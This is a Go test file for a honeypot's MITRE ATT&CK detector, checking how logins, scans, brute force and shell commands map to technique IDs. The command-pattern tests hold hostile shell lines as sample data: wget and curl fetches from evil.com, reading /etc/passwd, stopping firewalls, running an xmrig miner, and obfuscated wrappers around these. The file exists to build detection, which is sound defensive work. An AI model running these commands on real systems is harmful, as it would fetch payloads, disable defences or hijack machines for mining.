/*
©AngelaMos | 2026
detector_test.go

Tests for the rules that find ATT&CK techniques in events

TestProgramsAreMatchedByName is the place for a command line that was classified
wrong, because it compares all techniques. TestCommandPatterns looks for one.

Tests:
  A login, an exploit, a scan and a command have the technique that fits
  Programs are found by name, also behind sudo, in sh -c and after a pipe
  Commands to FTP, MySQL and Redis have no technique
  Five logins in five minutes are a brute force, however they are spread
  Three services in a minute are a scan, which is reported once a minute
  Silent addresses are forgotten, and only the newest logins are kept

Connects to:
  detector.go, commands.go - the code under test
  index_test.go - uses testEvent() and testCommandEvent() as well
*/

package mitre

import (
	"encoding/json"
	"fmt"
	"slices"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/CarterPerez-dev/hive/pkg/types"
)

func testEvent(
	et types.EventType, st types.ServiceType,
) *types.Event {
	return &types.Event{
		EventType:   et,
		ServiceType: st,
		SourceIP:    "203.0.113.1",
		Timestamp:   time.Now().UTC(),
	}
}

func testCommandEvent(cmd string) *types.Event {
	data, _ := json.Marshal(map[string]string{"command": cmd})
	ev := testEvent(types.EventCommand, types.ServiceSSH)
	ev.ServiceData = data
	return ev
}

func detectionIDs(
	dets []*types.MITREDetection,
) []string {
	ids := make([]string, len(dets))
	for i, d := range dets {
		ids[i] = d.TechniqueID
	}
	return ids
}

func TestLoginSuccessDetectsValidAccounts(t *testing.T) {
	d := NewDetector()
	ev := testEvent(
		types.EventLoginSuccess, types.ServiceHTTP,
	)

	dets := d.Detect(ev)
	ids := detectionIDs(dets)
	assert.Contains(t, ids, "T1078")
}

func TestSSHLoginDetectsRemoteService(t *testing.T) {
	d := NewDetector()
	ev := testEvent(
		types.EventLoginSuccess, types.ServiceSSH,
	)

	dets := d.Detect(ev)
	ids := detectionIDs(dets)
	assert.Contains(t, ids, "T1078")
	assert.Contains(t, ids, "T1021.004")
}

func TestCommandDetectsExecution(t *testing.T) {
	d := NewDetector()
	ev := testCommandEvent("ls")

	dets := d.Detect(ev)
	ids := detectionIDs(dets)
	assert.Contains(t, ids, "T1059.004")
}

func TestExploitDetectsInitialAccess(t *testing.T) {
	d := NewDetector()
	ev := testEvent(
		types.EventExploit, types.ServiceHTTP,
	)

	dets := d.Detect(ev)
	ids := detectionIDs(dets)
	assert.Contains(t, ids, "T1190")
}

func TestScanDetectsReconnaissance(t *testing.T) {
	d := NewDetector()
	ev := testEvent(
		types.EventScan, types.ServiceSSH,
	)

	dets := d.Detect(ev)
	ids := detectionIDs(dets)
	assert.Contains(t, ids, "T1595")
}

func TestCommandPatterns(t *testing.T) {
	tests := []struct {
		name   string
		cmd    string
		wantID string
	}{
		{"wget triggers transfer", "wget http://evil.com/mal", "T1105"},
		{"curl triggers transfer", "curl http://evil.com/mal", "T1105"},
		{"crontab triggers persistence", "crontab -l", "T1053.003"},
		{"cat passwd triggers discovery", "cat /etc/passwd", "T1082"},
		{"ifconfig triggers network", "ifconfig", "T1016"},
		{"ps aux triggers process", "ps aux", "T1057"},
		{"ls triggers file discovery", "ls /etc", "T1083"},
		{"xmrig triggers cryptomining", "xmrig --donate-level 0", "T1496"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			d := NewDetector()
			ev := testCommandEvent(tt.cmd)
			dets := d.Detect(ev)
			ids := detectionIDs(dets)
			assert.Contains(t, ids, tt.wantID)
		})
	}
}

func TestProgramsAreMatchedByName(t *testing.T) {
	tests := []struct {
		cmd  string
		want []string
	}{
		{"systemctl stop firewalld", nil},
		{"/etc/init.d/iptables stop", nil},
		{"mkdir -p /tmp/.hidden", nil},
		{"chmod +x .hidden", nil},
		{"unzip a.zip", nil},
		{"less /etc/motd", nil},
		{"sudo rm -f id ps", nil},
		{"while read id; do kill $id; done", nil},
		{`echo "wget is; id"`, nil},
		{"ls 2>&1", []string{"T1083"}},
		{"id", []string{"T1082"}},
		{"/usr/bin/id", []string{"T1082"}},
		{"w", []string{"T1057"}},
		{"top -b -n1", []string{"T1057"}},
		{"ip a", []string{"T1016"}},
		{"ss -tlnp", []string{"T1016"}},
		{"cat</etc/passwd", []string{"T1082", "T1083"}},
		{"cat /etc/passwd | head", []string{"T1082", "T1083"}},
		{"lwp-download http://x/a", []string{"T1105"}},
		{"cd /tmp && wget http://x/a", []string{"T1105"}},
		{"cd /tmp;ps aux", []string{"T1057"}},
		{"ls\nid", []string{"T1082", "T1083"}},
		{"(crontab -l; echo x)|crontab", []string{"T1053.003"}},
		{"echo x >> /etc/cron.d/x", []string{"T1053.003"}},
		{"echo $(id) `ps`", []string{"T1057", "T1082"}},
		{"for a in x y; do wget http://x/$a; done", []string{"T1105"}},
		{"if true; then curl http://x; fi", []string{"T1105"}},
		{"LC_ALL=C sudo -n nohup wget http://x/a &", []string{"T1105"}},
		{"sudo -u root wget http://x/a", []string{"T1105"}},
		{"sudo -u www-data /usr/bin/id", []string{"T1082"}},
		{"sudo -uroot wget http://x/a", []string{"T1105"}},
		{"sudo -iu id -p '' -- ps", []string{"T1057"}},
		{"sudo -u; id", []string{"T1082"}},
		{"/bin/busybox wget http://x/a", []string{"T1105"}},
		{"timeout 10 wget http://x/a", []string{"T1105"}},
		{"timeout -s KILL 10 wget http://x/a", []string{"T1105"}},
		{"xargs -I {} wget {}", []string{"T1105"}},
		{"exec -a top wget http://x/a", []string{"T1105"}},
		{`w""get http://x/a`, []string{"T1105"}},
		{`sh -c "wget http://x/a; id"`, []string{"T1082", "T1105"}},
		{`bash -c 'sh -c "ps"'`, []string{"T1057"}},
		{"bash -lc 'wget http://x/a'", []string{"T1105"}},
		{"sh -xc 'wget http://x/a'", []string{"T1105"}},
		{"su -lc id www-data", []string{"T1082"}},
		{"bash --rcfile id", nil},
		{`eval "curl http://x/a"`, []string{"T1105"}},
		{"subsystem sftp", []string{"T1105"}},
		{"./xmrig -o stratum+tcp://pool:3333", []string{"T1496"}},
		{"wget http://x/XMRig.tar.gz", []string{"T1105", "T1496"}},
	}

	for _, tt := range tests {
		t.Run(tt.cmd, func(t *testing.T) {
			ids := detectionIDs(
				NewDetector().Detect(testCommandEvent(tt.cmd)),
			)
			assert.ElementsMatch(t,
				append([]string{"T1059.004"}, tt.want...), ids,
			)
		})
	}
}

func TestOnlyAShellRunsShellCommands(t *testing.T) {
	for service, data := range map[types.ServiceType]string{
		types.ServiceRedis: `{"command": "PING", "raw": "PING"}`,
		types.ServiceFTP:   `{"command": "USER", "arg": "anonymous"}`,
		types.ServiceMySQL: `{"query": "SELECT id FROM wp_users"}`,
	} {
		t.Run(service.String(), func(t *testing.T) {
			ev := testEvent(types.EventCommand, service)
			ev.ServiceData = json.RawMessage(data)
			assert.Empty(t, NewDetector().Detect(ev))
		})
	}
}

func TestBruteForceDetection(t *testing.T) {
	d := NewDetector()
	now := time.Now().UTC()

	for i := range 4 {
		ev := &types.Event{
			EventType:   types.EventLoginFailed,
			ServiceType: types.ServiceSSH,
			SourceIP:    "203.0.113.1",
			Timestamp: now.Add(
				time.Duration(i) * time.Second,
			),
		}
		dets := d.Detect(ev)
		ids := detectionIDs(dets)
		assert.NotContains(t, ids, "T1110")
	}

	fifth := &types.Event{
		EventType:   types.EventLoginFailed,
		ServiceType: types.ServiceSSH,
		SourceIP:    "203.0.113.1",
		Timestamp:   now.Add(4 * time.Second),
	}
	dets := d.Detect(fifth)
	ids := detectionIDs(dets)
	assert.Contains(t, ids, "T1110")
}

func TestBruteForceWindowExpiry(t *testing.T) {
	d := NewDetector()
	now := time.Now().UTC()

	for i := range 4 {
		ev := &types.Event{
			EventType:   types.EventLoginFailed,
			ServiceType: types.ServiceSSH,
			SourceIP:    "203.0.113.1",
			Timestamp: now.Add(
				time.Duration(i) * time.Second,
			),
		}
		d.Detect(ev)
	}

	stale := &types.Event{
		EventType:   types.EventLoginFailed,
		ServiceType: types.ServiceSSH,
		SourceIP:    "203.0.113.1",
		Timestamp:   now.Add(6 * time.Minute),
	}
	dets := d.Detect(stale)
	ids := detectionIDs(dets)
	assert.NotContains(t, ids, "T1110")
}

func TestLoginFloodKeepsOnlyTheNewestLogins(t *testing.T) {
	d := NewDetector()
	start := time.Now().UTC()

	for i := range 1000 {
		ev := testEvent(types.EventLoginFailed, types.ServiceFTP)
		ev.Timestamp = start.Add(time.Duration(i) * time.Millisecond)
		assert.Equal(t, i+1 >= bruteForceThreshold,
			slices.Contains(detectionIDs(d.Detect(ev)), "T1110"),
			"login %d", i+1,
		)
	}
	assert.Len(t, d.state["203.0.113.1"].authHits, bruteForceThreshold)
}

func TestAddressesThatLeftAreForgotten(t *testing.T) {
	d := NewDetector()
	start := time.Now().UTC()
	contact := func(ip string, after time.Duration) {
		ev := testEvent(types.EventConnect, types.ServiceSSH)
		ev.SourceIP, ev.Timestamp = ip, start.Add(after)
		d.Detect(ev)
	}

	const addresses = 1000
	for i := range addresses {
		contact(fmt.Sprintf("2001:db8::%x", i), 0)
	}
	require.Len(t, d.state, addresses)

	contact("203.0.113.9", bruteForceWindow+time.Second)
	assert.Len(t, d.state, 1)
}

func TestSlowBruteForceSurvivesTheCleanup(t *testing.T) {
	start := time.Now().UTC()
	login := func(d *Detector, after time.Duration) bool {
		ev := testEvent(types.EventLoginFailed, types.ServiceFTP)
		ev.Timestamp = start.Add(after)
		return slices.Contains(detectionIDs(d.Detect(ev)), "T1110")
	}

	const longestPause = bruteForceWindow/(bruteForceThreshold-1) -
		time.Second
	steady := NewDetector()
	for i := range 3 * bruteForceThreshold {
		assert.Equal(t,
			i+1 >= bruteForceThreshold,
			login(steady, time.Duration(i)*longestPause),
			"login %d", i+1,
		)
	}

	interrupted := NewDetector()
	for range bruteForceThreshold - 1 {
		assert.False(t, login(interrupted, 0))
	}
	assert.True(t, login(interrupted, bruteForceWindow-time.Second))
}

func TestServiceScanDetection(t *testing.T) {
	d := NewDetector()
	now := time.Now().UTC()

	contacts := []*types.Event{
		testEvent(types.EventConnect, types.ServiceSSH),
		testEvent(types.EventRequest, types.ServiceHTTP),
		testEvent(types.EventConnect, types.ServiceFTP),
	}

	var lastDets []*types.MITREDetection
	for i, ev := range contacts {
		ev.Timestamp = now.Add(time.Duration(i) * time.Second)
		lastDets = d.Detect(ev)
	}

	ids := detectionIDs(lastDets)
	assert.Contains(t, ids, "T1046")
}

func TestServiceScanIsReportedOncePerWindow(t *testing.T) {
	d := NewDetector()
	start := time.Now().UTC()
	reported := func(
		et types.EventType, st types.ServiceType, after time.Duration,
	) bool {
		ev := testEvent(et, st)
		ev.Timestamp = start.Add(after)
		return slices.Contains(detectionIDs(d.Detect(ev)), "T1046")
	}

	assert.False(t, reported(
		types.EventConnect, types.ServiceSSH, 0,
	))
	assert.False(t, reported(
		types.EventConnect, types.ServiceFTP, time.Second,
	))
	assert.True(t, reported(
		types.EventRequest, types.ServiceHTTP, 2*time.Second,
	), "a web request is the third service")

	assert.False(t, reported(
		types.EventConnect, types.ServiceMySQL, 3*time.Second,
	), "the same scan goes on")
	for _, et := range []types.EventType{
		types.EventLoginSuccess, types.EventCommand,
		types.EventRequest, types.EventDisconnect,
	} {
		assert.False(t, reported(
			et, types.ServiceSSH, 4*time.Second,
		), "%s is not a scan", et)
	}

	assert.False(t, reported(
		types.EventConnect, types.ServiceSSH, 90*time.Second,
	))
	assert.False(t, reported(
		types.EventConnect, types.ServiceFTP, 91*time.Second,
	))
	assert.True(t, reported(
		types.EventConnect, types.ServiceSMB, 92*time.Second,
	), "a later scan is reported again")
}

func TestOnlyANewContactReportsAScan(t *testing.T) {
	d := NewDetector()
	start := time.Now().UTC()
	reported := func(
		et types.EventType, st types.ServiceType, after time.Duration,
	) bool {
		ev := testEvent(et, st)
		ev.Timestamp = start.Add(after)
		return slices.Contains(detectionIDs(d.Detect(ev)), "T1046")
	}
	scan := func(after time.Duration) bool {
		reported(types.EventConnect, types.ServiceSSH, after)
		reported(types.EventConnect, types.ServiceFTP, after)
		return reported(types.EventConnect, types.ServiceMySQL, after)
	}

	require.True(t, scan(0))
	require.False(t, scan(scanWindow), "the same scan goes on")

	const later = scanWindow + time.Second
	for _, et := range []types.EventType{
		types.EventLoginSuccess, types.EventCommand,
		types.EventDisconnect,
	} {
		assert.False(t, reported(et, types.ServiceSSH, later), et)
	}
	assert.True(t, reported(
		types.EventConnect, types.ServiceSSH, later,
	))
}

func TestDisconnectNoDetection(t *testing.T) {
	d := NewDetector()
	ev := testEvent(
		types.EventDisconnect, types.ServiceSSH,
	)

	dets := d.Detect(ev)
	assert.Empty(t, dets)
}

func TestDetectionsIncludeTactic(t *testing.T) {
	d := NewDetector()
	ev := testEvent(
		types.EventExploit, types.ServiceHTTP,
	)

	dets := d.Detect(ev)
	require.NotEmpty(t, dets)

	for _, det := range dets {
		if det.TechniqueID == "T1190" {
			assert.NotEmpty(t, det.Tactic)
			return
		}
	}
	t.Fatal("expected T1190 detection")
}
